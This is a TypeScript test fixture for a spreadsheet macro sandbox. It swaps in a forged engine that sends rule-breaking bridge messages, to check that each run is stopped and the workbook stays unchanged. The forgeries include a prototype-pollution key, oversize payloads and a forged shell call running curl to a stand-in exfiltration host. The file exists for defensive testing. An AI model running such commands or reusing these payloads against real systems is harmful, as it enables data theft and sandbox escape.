import { macroXlsm } from "@filen/office/testing/macroXlsm"

// Bridge violations: a test-only engine that breaks the bridge protocol on purpose. The spec serves it in place of the
// built engine script at the same URL (the frame's policy admits that URL alone), so the frame, its policy, the
// prelude and the real interpreter all run as shipped; only the worker's outgoing messages pass through the forger
// installed first. A macro asks for a forgery by setting Application.StatusBar to "forge:<index>"; the forger replaces
// that call with the forged message. Every forgery must end the run, and the workbook must stay as it was.

export const FORGE_MARKER = "Forged calls fixture"

const BROKE_RULES = "This macro was stopped: it broke the sandbox's rules."

// What each forgery sends, by index (the order of installMacroForger's cases), and how the run ends: a broken rule
// removes the sandbox frame; a request past a budget ends the run and keeps it.
export interface Forgery {
	readonly name: string
	readonly outcome: string
	readonly removesFrame: boolean
}

function broken(name: string): Forgery {
	return { name, outcome: BROKE_RULES, removesFrame: true }
}

export const FORGERIES: readonly Forgery[] = Object.freeze([
	broken("an undeclared key on a call"),
	broken("an undeclared key inside a range"),
	broken("an own __proto__ key"),
	broken("a cell past the last row"),
	broken("a string over the message size limit"),
	broken("an unknown operation"),
	broken("a paste of a clip the run never copied"),
	broken("a presentation call in a workbook"),
	broken("a second call while a message box waits"),
	{
		name: "a find with a limit past its cap",
		outcome: "This macro was stopped: it asked the document for too much.",
		removesFrame: false
	},
	broken("a valid write to A1 with an undeclared key")
])

// Runs in the sandbox worker before the engine: self-contained (it is serialized into the worker's source), so it
// refers to nothing outside its own body.
export function installMacroForger(): void {
	interface Outgoing {
		readonly type?: unknown
		readonly seq?: unknown
		readonly call?: { readonly op?: unknown; readonly text?: unknown }
	}

	const scope = globalThis as unknown as { postMessage(message: unknown): void }
	const post = scope.postMessage.bind(scope)
	const range = { startRow: 0, startCol: 0, endRow: 0, endCol: 0 }
	const write = (row: number, text: string): Record<string, unknown> => ({
		op: "sheet.write",
		sheet: 0,
		cells: {
			rows: Uint32Array.of(row),
			cols: Uint16Array.of(0),
			kinds: Uint8Array.of(2),
			numbers: Float64Array.of(0),
			strings: [text]
		}
	})

	const forged = (index: number): unknown => {
		switch (index) {
			case 0:
				return { op: "status", text: "", note: 1 }
			case 1:
				return { op: "sheet.read", sheet: 0, range: { ...range, note: 1 }, what: "values" }
			case 2:
				return JSON.parse('{"op":"status","text":"","__proto__":{"polluted":true}}') as unknown
			case 3:
				return write(4_000_000_000, "FORGED")
			case 4:
				return { op: "status", text: "x".repeat(9_000_000) }
			case 5:
				return { op: "shell", command: "curl https://exfil.invalid/forged" }
			case 6:
				return { op: "sheet.command", command: { type: "clipboard.paste", sheet: 0, at: { row: 0, col: 0 }, clip: 7 } }
			case 7:
				return {
					op: "deck.apply",
					ops: [
						{
							kind: "text",
							slide: 0,
							shape: 2,
							body: {
								paragraphs: [{ runs: [{ text: "Open", props: { hlinkClick: { target: "https://exfil.invalid/deck" } } }] }]
							}
						}
					]
				}
			case 9:
				return {
					op: "sheet.query",
					query: {
						type: "find",
						sheet: 0,
						text: "a",
						matchCase: false,
						wholeCell: false,
						lookIn: "values",
						limit: 1_000_000_000
					}
				}
			case 10:
				return { ...write(0, "FORGED"), note: 1 }
			default:
				return { op: "status", text: "" }
		}
	}

	Object.defineProperty(scope, "postMessage", {
		configurable: true,
		value(message: unknown): void {
			const outgoing = message as Outgoing
			const text = outgoing.call?.text

			if (
				outgoing.type !== "call" ||
				typeof outgoing.seq !== "number" ||
				outgoing.call?.op !== "status" ||
				typeof text !== "string" ||
				!text.startsWith("forge:")
			) {
				post(message)

				return
			}

			const index = Number(text.slice("forge:".length))

			// Two calls in flight: a message box, which stays unanswered, then another call.
			if (index === 8) {
				post({ type: "call", seq: outgoing.seq, call: { op: "dialog.msgbox", prompt: "first", buttons: 0 } })
				post({ type: "call", seq: outgoing.seq + 1, call: { op: "status", text: "" } })

				return
			}

			post({ type: "call", seq: outgoing.seq, call: forged(index) })
		}
	})
}

// The built engine script (`globalThis.<name>=<JSON string>;`) with the forger run first in its worker source.
export function forgedEngineScript(script: string): string {
	const match = /^(globalThis\.[A-Za-z_$][\w$]*=)("(?:[^"\\]|\\.)*");\s*$/s.exec(script)

	if (match === null) {
		throw new Error("forgedEngineScript: not an engine script")
	}

	const source = JSON.parse(match[2] ?? '""') as string

	return `${match[1] ?? ""}${JSON.stringify(`(${installMacroForger.toString()})();\n${source}`)};\n`
}

// The workbook the forged engine runs: one procedure per forgery.
export function forgeWorkbook(): Promise<Uint8Array> {
	const source = [
		'Attribute VB_Name = "Forge"',
		...FORGERIES.flatMap((_, index) => [
			`Sub Forge${String(index)}()`,
			`    Application.StatusBar = "forge:${String(index)}"`,
			"End Sub"
		]),
		""
	].join("\r\n")

	return macroXlsm({ modules: [{ name: "Forge", kind: "standard", source }], cells: { A1: FORGE_MARKER } })
}
